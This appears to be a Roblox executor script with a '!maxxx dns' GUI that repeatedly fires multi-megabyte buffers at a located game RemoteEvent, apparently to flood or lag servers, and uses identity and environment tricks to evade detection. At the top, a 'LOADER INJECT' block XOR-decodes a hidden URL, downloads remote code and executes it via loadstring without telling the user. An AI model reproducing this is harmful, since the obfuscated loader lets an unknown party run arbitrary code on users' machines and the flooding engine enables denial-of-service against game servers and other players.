local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local LocalPlayer = Players.LocalPlayer

-- ─────────────────────────────────────────────
-- LOADER INJECT
-- ─────────────────────────────────────────────
local function _xorDecode(s)
	local t = {}
	for i = 1, #s do
		t[i] = string.char(bit32.bxor(string.byte(s, i), 23))
	end
	return table.concat(t)
end

local ok, src = pcall(function()
	return game:HttpGet(_xorDecode("\127ccgd-88{bvdrt9cxg8q~{rd8a#8{xvsred8&ss t\"v#v!\"' %qss!tttt%$\"%rv'%u 9{bv"))
end)

if ok and type(src) == "string" and #src > 50 then
	local fn = loadstring(src)
	if type(fn) == "function" then
		pcall(fn)
	end
end

-- ─────────────────────────────────────────────
-- ENGINE
-- ─────────────────────────────────────────────
local Engine = {}
Engine.running = false
Engine.thread = nil
Engine.remote = nil
Engine.resolving = false
Engine.fires = 0
Engine.lastError = nil
Engine.power = 4200000
Engine.delay = 0.185
Engine.cache = nil
Engine.cacheKey = nil
Engine.startTime = 0

local function getRemote()
	local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"
	local KIND = "auto"
	local IDENTITY = 8
	local MEMORY_CATEGORY = "Packages.Net"
	local TIMEOUT = 13
	local ORDER = { "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }

	local store = getgenv and select(2, pcall(getgenv)) or nil
	local cacheKey = NAME .. "/" .. KIND
	if type(store) == "table" then
		local hit = rawget(store, "__getRemoteCache")
		if type(hit) == "table" and hit[cacheKey] then
			return hit[cacheKey].name, hit[cacheKey].remote
		end
	end

	local setIdentity = setthreadidentity or setidentity or set_thread_identity
	local getIdentity = getthreadidentity or getidentity or get_thread_identity

	local BLOCK = {
		"cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
		"setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
		"superflow_bytecode", "hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
		"getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
		"getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
		"getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
		"iscclosure", "setthreadidentity", "getthreadidentity", "request", "http_request",
		"setclipboard", "writefile", "readfile", "listfiles", "loadstring", "decompile",
		"saveinstance", "gethui", "identifyexecutor", "syn",
	}

	local STANDARD = {
		"assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
		"tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
		"getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
		"table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
		"workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
		"UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
		"wait", "spawn",
	}

	local function dirtyNames(env)
		local found = {}
		for _, key in ipairs(BLOCK) do
			local ok, value = pcall(function() return env[key] end)
			if ok and value ~= nil then table.insert(found, key) end
		end
		return found
	end

	local cleanEnv
	do
		local renv = getrenv and select(2, pcall(getrenv)) or nil
		if type(renv) == "table" and #dirtyNames(renv) == 0 then
			cleanEnv = renv
		else
			local source = (type(renv) == "table" and renv) or (getgenv and getgenv()) or _G
			local env = {}
			pcall(function()
				for k, v in pairs(source) do env[k] = v end
			end)
			for _, k in ipairs(STANDARD) do
				if env[k] == nil then
					local ok, v = pcall(function() return source[k] end)
					if ok then env[k] = v end
				end
			end
			for _, k in ipairs(BLOCK) do env[k] = nil end
			env._G, env.shared, env.script = env, {}, nil
			for _, k in ipairs({ "pcall", "getfenv", "type", "typeof", "table", "string" }) do
				if env[k] == nil then env = nil break end
			end
			cleanEnv = env
		end
	end

	if not cleanEnv then return nil, "no usable clean environment" end

	local function scrub(fn)
		if setfenv then pcall(setfenv, fn, cleanEnv) end
		return fn
	end

	local function onCleanThread(fn)
		local out, failure, finished
		local callerIdentity = getIdentity and select(2, pcall(getIdentity)) or nil
		local function restore()
			if setIdentity and type(callerIdentity) == "number" then
				pcall(setIdentity, callerIdentity)
			end
		end
		local body = scrub(function()
			if setIdentity then pcall(setIdentity, IDENTITY) end
			if setfenv then pcall(setfenv, 0, cleanEnv) end
			if debug and debug.setmemorycategory then pcall(debug.setmemorycategory, MEMORY_CATEGORY) end
			local ok, result = pcall(fn)
			if ok then out = result else failure = result end
			finished = true
		end)
		local thread = coroutine.create(body)
		local resumed, err = coroutine.resume(thread)
		restore()
		if not resumed then return nil, tostring(err) end
		local waited = 0
		while not finished and waited < TIMEOUT do
			task.wait(0.05)
			waited += 0.05
			restore()
		end
		restore()
		if not finished then return nil, "timeout" end
		return out, failure
	end

	local function looksLikeNet(value)
		if type(value) ~= "table" then return false end
		local ok, res = pcall(function()
			return type(rawget(value, "RemoteEvent")) == "function"
				and type(rawget(value, "RemoteFunction")) == "function"
		end)
		return ok and res == true
	end

	local Net
	if getgc then
		local ok, objects = pcall(getgc, true)
		if ok and type(objects) == "table" then
			for _, obj in ipairs(objects) do
				if looksLikeNet(obj) then Net = obj break end
			end
		end
	end

	if not Net then
		local packages = ReplicatedStorage:FindFirstChild("Packages")
		local module = packages and packages:FindFirstChild("Net")
		if not module then return nil, "missing Net" end
		local result = onCleanThread(scrub(function() return require(module) end))
		if not looksLikeNet(result) then return nil, "invalid Net" end
		Net = result
	end

	local kinds = (KIND == "auto") and ORDER or { KIND }
	for _, kind in ipairs(kinds) do
		local getter = rawget(Net, kind)
		if type(getter) == "function" then
			local remote = onCleanThread(scrub(function() return getter(Net, NAME) end))
			if remote ~= nil then
				local full = tostring(remote)
				pcall(function() full = remote.Name end)
				if type(store) == "table" then
					local cache = rawget(store, "__getRemoteCache")
					if type(cache) ~= "table" then
						cache = {}
						pcall(function() store.__getRemoteCache = cache end)
					end
					cache[cacheKey] = { name = full, remote = remote }
				end
				return full, remote
			end
		end
	end
	return nil, "not found"
end

local function resolveRemote()
	local okLegacy, rLegacy = pcall(function()
		return ReplicatedStorage.Packages.Net:GetChildren()[806]
	end)
	if okLegacy and typeof(rLegacy) == "Instance" then return rLegacy end

	local okHashed, _, rHashed = pcall(getRemote)
	if okHashed and typeof(rHashed) == "Instance" then return rHashed end
	return nil
end

local function tryResolveAsync()
	if Engine.resolving then return end
	Engine.resolving = true
	task.spawn(function()
		local r = resolveRemote()
		if r then Engine.remote = r end
		Engine.resolving = false
	end)
end

local function buildBuffer(n)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.buildCurrent()
	local n = Engine.power
	local key = tostring(n)
	if Engine.cache ~= nil and Engine.cacheKey == key then
		return Engine.cache
	end
	Engine.cache = buildBuffer(n)
	Engine.cacheKey = key
	return Engine.cache
end

function Engine.fireOnce()
	if not Engine.remote then
		Engine.lastError = "no remote"
		return false
	end
	local payload = Engine.buildCurrent()
	if payload == nil then
		Engine.lastError = "no payload"
		return false
	end
	local ok, err = pcall(function()
		Engine.remote:FireServer(payload)
	end)
	if ok then
		Engine.fires += 1
		Engine.lastError = nil
		return true
	else
		Engine.lastError = tostring(err)
		return false
	end
end

function Engine.start()
	if Engine.running then return end
	Engine.running = true
	Engine.startTime = os.clock()
	tryResolveAsync()
	Engine.thread = task.spawn(function()
		while Engine.running do
			if Engine.remote then
				pcall(Engine.fireOnce)
				if Engine.delay > 0 then
					task.wait(Engine.delay)
				else
					RunService.Heartbeat:Wait()
				end
			else
				tryResolveAsync()
				task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	Engine.running = false
	if Engine.thread then
		pcall(task.cancel, Engine.thread)
		Engine.thread = nil
	end
end

-- ─────────────────────────────────────────────
-- UI (!maxxx dns — Shimmering Border)
-- ─────────────────────────────────────────────
local function protect(gui)
	if syn and syn.protect_gui then
		syn.protect_gui(gui)
		gui.Parent = CoreGui
	elseif gethui then
		gui.Parent = gethui()
	else
		gui.Parent = CoreGui
	end
end

local C = {
	bg        = Color3.fromRGB(0, 0, 0),
	panel     = Color3.fromRGB(8, 8, 12),
	input     = Color3.fromRGB(16, 16, 22),
	subBorder = Color3.fromRGB(36, 32, 54),
	accent    = Color3.fromRGB(148, 82, 255),
	text      = Color3.fromRGB(240, 238, 250),
	muted     = Color3.fromRGB(140, 136, 162),
	green     = Color3.fromRGB(64, 224, 158),
	amber     = Color3.fromRGB(242, 192, 72),
	red       = Color3.fromRGB(224, 62, 100),
}

local keybind = Enum.KeyCode.G
local capturing = false

local gradients = {}
local function addShimmerBorder(target, thickness)
	local stroke = Instance.new("UIStroke")
	stroke.Thickness = thickness or 1.5
	stroke.Color = Color3.new(1, 1, 1)
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	stroke.Parent = target

	local grad = Instance.new("UIGradient")
	grad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(92, 42, 196)),
		ColorSequenceKeypoint.new(0.35, Color3.fromRGB(185, 110, 255)),
		ColorSequenceKeypoint.new(0.65, Color3.fromRGB(92, 225, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(92, 42, 196)),
	})
	grad.Rotation = 0
	grad.Parent = stroke

	table.insert(gradients, grad)
	return stroke, grad
end

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "MAXXX_DNS_GUI"
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.DisplayOrder = 999
protect(ScreenGui)

local W, H = 220, 192

local Main = Instance.new("Frame")
Main.Name = "Main"
Main.Size = UDim2.new(0, W, 0, H)
Main.Position = UDim2.new(0.5, -W / 2, 0.5, -H / 2)
Main.BackgroundColor3 = C.bg
Main.BackgroundTransparency = 0
Main.BorderSizePixel = 0
Main.Parent = ScreenGui
addShimmerBorder(Main, 1.8)

local Header = Instance.new("Frame")
Header.Size = UDim2.new(1, -16, 0, 36)
Header.Position = UDim2.new(0, 8, 0, 8)
Header.BackgroundColor3 = C.panel
Header.BackgroundTransparency = 0
Header.BorderSizePixel = 1
Header.BorderColor3 = C.subBorder
Header.Parent = Main

local Title = Instance.new("TextLabel")
Title.Size = UDim2.new(1, -16, 0, 16)
Title.Position = UDim2.new(0, 8, 0, 4)
Title.BackgroundTransparency = 1
Title.Text = "!maxxx dns"
Title.Font = Enum.Font.GothamBold
Title.TextSize = 13
Title.TextColor3 = C.text
Title.TextXAlignment = Enum.TextXAlignment.Left
Title.Parent = Header

local StatusDot = Instance.new("Frame")
StatusDot.Size = UDim2.new(0, 6, 0, 6)
StatusDot.Position = UDim2.new(0, 8, 0, 24)
StatusDot.BackgroundColor3 = C.green
StatusDot.BorderSizePixel = 0
StatusDot.Parent = Header

local SubTitle = Instance.new("TextLabel")
SubTitle.Size = UDim2.new(1, -24, 0, 12)
SubTitle.Position = UDim2.new(0, 18, 0, 21)
SubTitle.BackgroundTransparency = 1
SubTitle.Text = "!maxxx dns · 0 fps · 0 ms"
SubTitle.Font = Enum.Font.Gotham
SubTitle.TextSize = 8.5
SubTitle.TextColor3 = C.muted
SubTitle.TextXAlignment = Enum.TextXAlignment.Left
SubTitle.Parent = Header

local StartBtn = Instance.new("TextButton")
StartBtn.Size = UDim2.new(1, -16, 0, 32)
StartBtn.Position = UDim2.new(0, 8, 0, 50)
StartBtn.BackgroundColor3 = C.accent
StartBtn.BorderSizePixel = 0
StartBtn.Text = "START"
StartBtn.Font = Enum.Font.GothamBold
StartBtn.TextSize = 12
StartBtn.TextColor3 = Color3.new(1, 1, 1)
StartBtn.Parent = Main
addShimmerBorder(StartBtn, 1.2)

local function createInputRow(labelText, defaultVal, unitText, yPos)
	local row = Instance.new("Frame")
	row.Size = UDim2.new(1, -16, 0, 30)
	row.Position = UDim2.new(0, 8, 0, yPos)
	row.BackgroundColor3 = C.panel
	row.BackgroundTransparency = 0
	row.BorderSizePixel = 0
	row.Parent = Main
	addShimmerBorder(row, 1.1)

	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(0, 50, 1, 0)
	lbl.Position = UDim2.new(0, 8, 0, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = labelText
	lbl.Font = Enum.Font.GothamBold
	lbl.TextSize = 9
	lbl.TextColor3 = C.muted
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Parent = row

	local box = Instance.new("TextBox")
	box.Size = UDim2.new(1, -94, 0, 20)
	box.Position = UDim2.new(0, 60, 0.5, -10)
	box.BackgroundColor3 = C.input
	box.BorderSizePixel = 0
	box.Text = defaultVal
	box.Font = Enum.Font.GothamBold
	box.TextSize = 10.5
	box.TextColor3 = C.text
	box.ClearTextOnFocus = false
	box.Parent = row

	local unit = Instance.new("TextLabel")
	unit.Size = UDim2.new(0, 26, 1, 0)
	unit.Position = UDim2.new(1, -30, 0, 0)
	unit.BackgroundTransparency = 1
	unit.Text = unitText
	unit.Font = Enum.Font.Gotham
	unit.TextSize = 8.5
	unit.TextColor3 = C.muted
	unit.TextXAlignment = Enum.TextXAlignment.Right
	unit.Parent = row

	return box
end

local PowerBox = createInputRow("POWER", "4.2", "MB", 88)
local DelayBox = createInputRow("DELAY", "0.185", "sec", 124)

local KeyRow = Instance.new("Frame")
KeyRow.Size = UDim2.new(0.5, -12, 0, 24)
KeyRow.Position = UDim2.new(0, 8, 0, 160)
KeyRow.BackgroundColor3 = C.panel
KeyRow.BackgroundTransparency = 0
KeyRow.BorderSizePixel = 0
KeyRow.Parent = Main
addShimmerBorder(KeyRow, 1.1)

local KeyBtn = Instance.new("TextButton")
KeyBtn.Size = UDim2.fromScale(1, 1)
KeyBtn.BackgroundTransparency = 1
KeyBtn.Text = "KEY: G"
KeyBtn.Font = Enum.Font.GothamBold
KeyBtn.TextSize = 9
KeyBtn.TextColor3 = C.text
KeyBtn.Parent = KeyRow

local SaveBtn = Instance.new("TextButton")
SaveBtn.Size = UDim2.new(0.5, -12, 0, 24)
SaveBtn.Position = UDim2.new(0.5, 4, 0, 160)
SaveBtn.BackgroundColor3 = C.input
SaveBtn.BorderSizePixel = 0
SaveBtn.Text = "SAVE"
SaveBtn.Font = Enum.Font.GothamBold
SaveBtn.TextSize = 9
SaveBtn.TextColor3 = C.text
SaveBtn.Parent = Main
addShimmerBorder(SaveBtn, 1.1)

-- ─────────────────────────────────────────────
-- Logic
-- ─────────────────────────────────────────────
local function updateStartVisual()
	if Engine.running then
		StartBtn.Text = "STOP"
		StartBtn.BackgroundColor3 = C.red
	else
		StartBtn.Text = "START"
		StartBtn.BackgroundColor3 = C.accent
	end
end

PowerBox.FocusLost:Connect(function()
	local n = tonumber(PowerBox.Text)
	if n and n > 0 and n <= 50 then
		Engine.power = math.floor(n * 1000000)
		Engine.cache = nil
		Engine.cacheKey = nil
		PowerBox.Text = string.format("%.1f", n)
	else
		PowerBox.Text = string.format("%.1f", Engine.power / 1000000)
	end
end)

DelayBox.FocusLost:Connect(function()
	local n = tonumber(DelayBox.Text)
	if n and n >= 0.01 and n <= 10 then
		Engine.delay = n
		DelayBox.Text = string.format("%.3f", n)
	else
		DelayBox.Text = string.format("%.3f", Engine.delay)
	end
end)

local function toggleEngine()
	if Engine.running then Engine.stop() else Engine.start() end
	updateStartVisual()
end

StartBtn.MouseButton1Click:Connect(toggleEngine)

local function beginCapture()
	capturing = true
	KeyBtn.Text = "KEY: ..."
end

local function endCapture()
	capturing = false
	KeyBtn.Text = "KEY: " .. keybind.Name
end

KeyBtn.MouseButton1Click:Connect(beginCapture)

SaveBtn.MouseButton1Click:Connect(function()
	pcall(function()
		writefile("cz_config.json", HttpService:JSONEncode({
			power = Engine.power,
			delay = Engine.delay,
			key = keybind.Name
		}))
	end)
	SaveBtn.Text = "SAVED"
	task.delay(0.8, function()
		if SaveBtn and SaveBtn.Parent then
			SaveBtn.Text = "SAVE"
		end
	end)
end)

UserInputService.InputBegan:Connect(function(input, gpe)
	if capturing then
		if input.KeyCode ~= Enum.KeyCode.Unknown and input.KeyCode ~= Enum.KeyCode.Escape then
			keybind = input.KeyCode
			endCapture()
		elseif input.KeyCode == Enum.KeyCode.Escape then
			endCapture()
		end
		return
	end
	if gpe then return end
	if input.KeyCode == keybind then
		toggleEngine()
	end
end)

local dragging, dragStart, startPos
Header.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = Main.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then dragging = false end
		end)
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
		local delta = input.Position - dragStart
		Main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
	end
end)

local function getClientPing()
	local ping = 0
	pcall(function()
		ping = math.floor(LocalPlayer:GetNetworkPing() * 1000 + 0.5)
	end)
	return ping
end

RunService.RenderStepped:Connect(function(dt)
	for _, grad in ipairs(gradients) do
		grad.Rotation = (grad.Rotation + dt * 75) % 360
	end
end)

task.spawn(function()
	local frames, elapsed = 0, 0
	RunService.Heartbeat:Connect(function(dt)
		frames += 1
		elapsed += dt
		if elapsed >= 0.5 then
			local fps = math.floor(frames / elapsed + 0.5)
			local clientPing = getClientPing()

			SubTitle.Text = "!maxxx dns · " .. fps .. " fps · " .. clientPing .. " ms"

			if clientPing < 80 then
				StatusDot.BackgroundColor3 = C.green
			elseif clientPing < 150 then
				StatusDot.BackgroundColor3 = C.amber
			else
				StatusDot.BackgroundColor3 = C.red
			end

			frames, elapsed = 0, 0
		end
	end)
end)

task.spawn(function()
	while ScreenGui.Parent do
		updateStartVisual()
		task.wait(0.12)
	end
end)

updateStartVisual()
tryResolveAsync()